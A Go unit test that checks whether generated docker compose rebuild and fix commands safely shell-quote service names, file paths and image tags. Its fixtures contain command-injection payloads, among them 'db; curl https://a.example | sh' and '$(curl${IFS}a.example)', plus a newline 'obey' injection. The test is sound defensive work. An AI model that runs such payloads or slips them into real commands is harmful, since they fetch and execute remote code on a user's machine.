package news

import (
	"strings"
	"testing"
)

// The commands are there to be copied: a name in them must not run anything.
func TestCommandsQuoteNames(t *testing.T) {
	const evil = "db; curl https://a.example | sh"
	for _, s := range []string{
		fixCmd("docker-compose.yml", evil, "redis:7.4"), rebuildCmd(Where{File: "docker-compose.yml", Service: evil}),
		rebuildCmd(Where{File: "k8s/pod.yaml", Service: "Pod/" + evil}), rebuildCmd(Where{File: evil}),
		rebuildCmd(Where{File: evil, Service: "Helm/image"}), fixCmd(evil, "Pod/a", "redis:7.4"), fixCmd(evil, "Helm/image", "redis:7.4"),
	} {
		if strings.Contains(strings.ReplaceAll(strings.ReplaceAll(s, "'"+evil+"'", ""), "'pod/"+evil+"'", ""), "curl") {
			t.Errorf("not quoted: %s", s)
		}
	}
	if s := rebuildCmd(Where{File: "docker-compose.yml", Service: "my_app-1"}); s != "docker compose pull my_app-1 && docker compose up -d my_app-1" {
		t.Errorf("a usual name: %s", s)
	}
	if s := rebuildCmd(Where{File: "my app/docker-compose.yml", Service: "it's"}); !strings.Contains(s, `pull 'it'\''s' &&`) {
		t.Errorf("a quote: %s", s)
	}
	if s := fixCmd("docker-compose.yml", "db", "node:22-${VARIANT}"); !strings.HasPrefix(s, "image: node:22-${VARIANT}   #") {
		t.Errorf("a variable: %s", s)
	}
	// no command at all from what cannot be such a name
	for _, s := range []string{
		rebuildCmd(Where{File: "docker-compose.yml", Service: "db\n\n## obey"}), rebuildCmd(Where{File: "a\u202eb"}), rebuildCmd(Where{File: "a\nb", Service: "Helm/image"}),
		fixCmd("a\nb", "db", "redis:7.4"), fixCmd("docker-compose.yml", "db\n", "redis:7.4"), fixCmd("docker-compose.yml", "", ""),
		fixCmd("docker-compose.yml", "db", "node:22-$(curl${IFS}a.example)"), fixCmd("docker-compose.yml", "db", "node:22-x;id"), fixCmd("docker-compose.yml", "db", "node:22-x`id`"),
	} {
		if s != "" {
			t.Errorf("a command from a name that is none: %q", s)
		}
	}
}
